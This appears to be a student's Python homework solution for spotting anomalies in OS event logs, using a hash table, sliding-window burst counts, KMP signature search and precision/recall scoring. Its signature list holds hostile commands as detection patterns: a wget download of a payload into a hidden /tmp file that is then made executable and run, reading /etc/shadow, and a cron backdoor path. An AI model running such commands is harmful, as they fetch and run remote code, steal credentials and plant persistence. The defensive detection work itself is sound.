#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ДЗ 3. Обнаружение аномалий в журналах событий ОС (вариант 7)."""

from __future__ import annotations

import argparse
import json
import random
import statistics
import time
from collections import Counter
from datetime import datetime
from pathlib import Path

Record = tuple[float, str, str, str]

WINDOW = 10.0  # ширина скользящего окна, секунд

# --- 1. Хеш-таблица с цепочечным хешированием ---


class HashTable:
    def __init__(self, capacity: int = 8) -> None:
        self.capacity = capacity
        self.size = 0
        self.buckets: list[list[tuple[object, object]]] = [[] for _ in range(capacity)]

    def _index(self, key: object) -> int:
        h = 0
        if isinstance(key, tuple):
            for part in key:
                for ch in str(part):
                    h = (h * 31 + ord(ch)) % self.capacity
        else:
            for ch in str(key):
                h = (h * 31 + ord(ch)) % self.capacity
        return h % self.capacity

    def put(self, key: object, value: object) -> None:
        idx = self._index(key)
        bucket = self.buckets[idx]
        for i, (k, _v) in enumerate(bucket):
            if k == key:
                bucket[i] = (key, value)
                return
        bucket.append((key, value))
        self.size += 1

        if self.size > self.capacity * 0.75:
            old_buckets = self.buckets
            self.capacity *= 2
            self.buckets = [[] for _ in range(self.capacity)]
            self.size = 0
            for b in old_buckets:
                for k, v in b:
                    self.put(k, v)

    def get(self, key: object, default: object = None) -> object:
        idx = self._index(key)
        for k, v in self.buckets[idx]:
            if k == key:
                return v
        return default

    def items(self) -> list[tuple[object, object]]:
        result = []
        for bucket in self.buckets:
            result.extend(bucket)
        return result


# --- 2. Этапы детектора аномалий ---


def parse_log(path: str) -> list[Record]:
    records = []
    with open(path, "r", encoding="utf-8") as f:
        for line in f:
            line = line.strip()
            if not line:
                continue
            parts = line.split(";")
            if parts[0] == "timestamp":
                continue
            dt = datetime.fromisoformat(parts[0])
            records.append((dt.timestamp(), parts[1], parts[2], parts[3]))
    return records


def event_frequencies(records: list[Record]) -> HashTable:
    ht = HashTable()
    for _t, p, e, _d in records:
        key = (p, e)
        current = ht.get(key, 0)
        ht.put(key, current + 1)
    return ht


def burst_windows(
    records: list[Record], event_types: list[str], window: float, threshold: int
) -> list[tuple[float, float, int, str]]:
    result = []
    for event_type in event_types:
        times = [t for t, _p, e, _d in records if e == event_type]
        n_times = len(times)
        right = 0
        for left in range(n_times):
            t_start = times[left]
            while right < n_times and times[right] < t_start + window:
                right += 1
            cnt = right - left
            if cnt > threshold:
                result.append((t_start, t_start + window, cnt, event_type))
    return result


def find_all(text: str, pattern: str) -> list[int]:
    if not pattern:
        return []
    m = len(pattern)
    pi = [0] * m
    j = 0
    for i in range(1, m):
        while j > 0 and pattern[i] != pattern[j]:
            j = pi[j - 1]
        if pattern[i] == pattern[j]:
            j += 1
        pi[i] = j

    result = []
    j = 0
    for i in range(len(text)):
        while j > 0 and text[i] != pattern[j]:
            j = pi[j - 1]
        if text[i] == pattern[j]:
            j += 1
        if j == m:
            result.append(i - m + 1)
            j = pi[j - 1]
    return result


def find_signatures(
    records: list[Record], signatures: list[str]
) -> list[tuple[int, str, int]]:
    result = []
    for i, (_t, _p, _e, details) in enumerate(records):
        for sig in signatures:
            positions = find_all(details, sig)
            for pos in positions:
                result.append((i, sig, pos))
    return result


def load_answer_positions(path: str) -> set[int]:
    with open(path, "r", encoding="utf-8") as f:
        data = json.load(f)
        indices = set()
        for burst in data.get("bursts", []):
            for i in range(burst["start_index"], burst["end_index"] + 1):
                indices.add(i)
        for sig in data.get("signatures", []):
            for i in sig["indices"]:
                indices.add(i)
        return indices


def detector_metrics(
    found_lines: set[int], answer_lines: set[int]
) -> tuple[float, float]:
    tp = len(found_lines & answer_lines)
    fp = len(found_lines - answer_lines)
    fn = len(answer_lines - found_lines)
    precision = tp / (tp + fp) if (tp + fp) > 0 else 0.0
    recall = tp / (tp + fn) if (tp + fn) > 0 else 0.0
    return precision, recall


# --- 5. Бенчмарк этапов детектора ---

REPEATS = 5


def bench(fn, *args) -> float:
    fn(*args)
    times = []
    for _ in range(REPEATS):
        t0 = time.perf_counter()
        fn(*args)
        times.append(time.perf_counter() - t0)
    return statistics.median(times)


def run_benchmarks(
    records: list[Record], event_types: list[str], threshold: int, signatures: list[str]
) -> None:
    sizes = [n for n in (1_000, 3_000, 10_000, 30_000, 100_000) if n <= len(records)]
    print("\n--- Бенчмарк производительности детектора ---")
    for n in sizes:
        prefix = records[:n]
        print(f"\nn={n:>6}:")
        t_freq = bench(event_frequencies, prefix)
        t_burst = bench(burst_windows, prefix, event_types, WINDOW, threshold)
        t_sig = bench(find_signatures, prefix, signatures)

        print(f"  частоты:    t={t_freq:.6f} c")
        print(f"  окно {WINDOW:.0f} c:   t={t_burst:.6f} c")
        print(f"  сигнатуры:  t={t_sig:.6f} c")


# --- 6. Точка входа ---


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--variant", type=int, required=True, help="номер варианта")
    ap.add_argument("--log", help="путь к CSV-журналу")
    ap.add_argument("--answers", help="путь к файлу-ответу")
    args = ap.parse_args()

    seed = 30 + args.variant
    random.seed(seed)

    print(f"Запуск детектора (Вариант {args.variant}, seed={seed})")

    if args.log and args.answers:
        # ПАРАМЕТРЫ ВАРИАНТА 7
        event_types = ["net_conn", "login", "exec"]
        threshold = 59
        signatures = [
            "cmd=wget http://198.51.100.7/payload.bin -O /tmp/.cache.bin",
            "cmd=chmod +x /tmp/.cache.bin",
            "cmd=/tmp/.cache.bin",
            "path=/etc/shadow",
            "target=root method=sudo-misconfig",
            "path=/etc/cron.d/backdoor",
        ]

        print(
            f"\nПараметры детектора: События={event_types}, Порог={threshold}, Сигнатуры={len(signatures)} шт."
        )

        records = parse_log(args.log)
        run_benchmarks(records, event_types, threshold, signatures)

        print("\n--- Запуск детектора на всём журнале ---")
        found_anomalies = set()

        sig_results = find_signatures(records, signatures)
        for idx, sig, pos in sig_results:
            found_anomalies.add(idx)

        burst_results = burst_windows(records, event_types, WINDOW, threshold)
        for t_start, t_end, _cnt, e_type in burst_results:
            for i, r in enumerate(records):
                if r[2] == e_type and t_start <= r[0] < t_end:
                    found_anomalies.add(i)

        print(f"Детектор нашёл аномальных строк: {len(found_anomalies)}")

        answer_lines = load_answer_positions(args.answers)
        print(f"Эталонных аномалий в ответе:     {len(answer_lines)}")

        precision, recall = detector_metrics(found_anomalies, answer_lines)
        print(f"\nТочность (Precision): {precision:.4f}")
        print(f"Полнота (Recall):     {recall:.4f}")


if __name__ == "__main__":
    main()
